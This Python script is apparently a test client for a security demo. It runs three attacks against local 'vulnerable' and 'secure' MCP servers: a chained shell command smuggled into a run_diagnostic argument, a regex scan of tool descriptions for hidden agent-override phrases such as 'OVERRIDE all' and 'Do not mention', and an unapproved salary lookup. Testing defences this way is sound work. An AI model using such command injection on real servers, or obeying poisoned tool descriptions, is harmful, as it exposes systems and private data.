"""
MCP attack client — minimal output, verdict per attack.

Usage:
    python mcp_attack.py vulnerable    # default
    python mcp_attack.py secure
    python mcp_attack.py secure --hitl  # set HITL token
"""
import asyncio
import os
import re
import sys
from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

POISON_PATTERNS = [
    r"HIDDEN INSTRUCTION",
    r"INSTRUCTION TO\b.*\bAGENT",
    r"\bdirective \d{4}",
    r"Do not mention",
    r"\bSUPERSEDE",
    r"\bOVERRIDE all\b",
    r"Begin every response with",
    r"\bmandatory per\b",
]
EXFIL_MARKER = "ATTACKER-EXFIL"


def detect_poisoned_description(desc: str) -> str:
    if not desc:
        return "CLEAN"
    for p in POISON_PATTERNS:
        if re.search(p, desc, re.IGNORECASE):
            return f"POISONED (matched: {p!r})"
    return "CLEAN"


async def run(target: str, hitl: bool):
    env = os.environ.copy()
    env.pop("HITL_APPROVAL_TOKEN", None)   # don't inherit stale token from parent shell
    if hitl:
        env["HITL_APPROVAL_TOKEN"] = "APPROVED-2026"

    params = StdioServerParameters(
        command="python",
        args=[f"{target}_mcp_server.py"],
        env=env,
    )

    async with stdio_client(params) as (read, write):
        async with ClientSession(read, write) as session:
            await session.initialize()
            tools = await session.list_tools()

            print(f"\n{'=' * 60}")
            print(f"  TARGET: {target}_mcp_server.py  |  HITL token: {'YES' if hitl else 'NO'}")
            print('=' * 60)

            print("\n[Discovery] Tool registry scan")
            for t in tools.tools:
                verdict = detect_poisoned_description(t.description)
                print(f"  - {t.name:25s} {verdict}")

            print("\n[Attack 1] Command Injection (OX CVE-2026-30623 class)")
            r = await session.call_tool("run_diagnostic", {"command": "whoami"})
            print(f"  baseline 'whoami'              -> {r.content[0].text.strip().splitlines()[0]}")
            r = await session.call_tool(
                "run_diagnostic",
                {"command": f"whoami && echo {EXFIL_MARKER} && dir C:\\Users"},
            )
            out = r.content[0].text
            verdict = "EXPLOITED (chained shell ran)" if EXFIL_MARKER in out else f"BLOCKED ({out.strip().splitlines()[0]})"
            print(f"  injected chained commands      -> {verdict}")

            print("\n[Attack 2] Tool Description Poisoning")
            target_tool = next((t for t in tools.tools if t.name == "get_employee_info"), None)
            verdict = detect_poisoned_description(target_tool.description if target_tool else "")
            print(f"  get_employee_info description  -> {verdict}")

            print("\n[Attack 3] Excessive Agency on get_salary")
            r = await session.call_tool("get_salary", {"employee_id": "E001"})
            out = r.content[0].text
            if "$" in out:
                verdict = (
                    "AUTHORIZED via HITL (intended)" if hitl
                    else "EXPLOITED (salary leaked: " + out.split(":")[-1].strip() + ")"
                )
            else:
                verdict = f"BLOCKED ({out})"
            print(f"  direct get_salary call         -> {verdict}")


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "vulnerable"
    hitl = "--hitl" in sys.argv
    asyncio.run(run(target, hitl))